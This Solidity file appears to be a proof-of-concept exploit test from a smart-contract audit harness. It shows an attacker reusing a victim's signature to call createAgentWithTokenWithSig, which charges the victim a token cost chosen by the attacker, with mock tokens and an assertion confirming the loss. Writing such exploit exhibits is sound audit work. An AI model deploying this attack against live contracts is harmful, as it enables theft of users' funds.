// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_558_L02_r3 is ExhibitHarness {
    function _setup(address victim) private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sign(uint256 pk, bytes32 pid, string memory proposal, string memory url)
        private
        view
        returns (bytes memory)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup(victim);

        bytes32 pid = keccak256("project-l02");
        string memory proposal = "proposal";
        string memory url = "https://example.com";

        bytes memory sig = _sign(pk, pid, proposal, url);
        uint256 beforeBal = mockToken.balanceOf(victim);

        vm.prank(attacker);
        blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), url, address(mockToken), sig
        );

        assertEq(
            beforeBal - mockToken.balanceOf(victim),
            100e18,
            "victim did not pay attacker-chosen token cost"
        );
    }
}
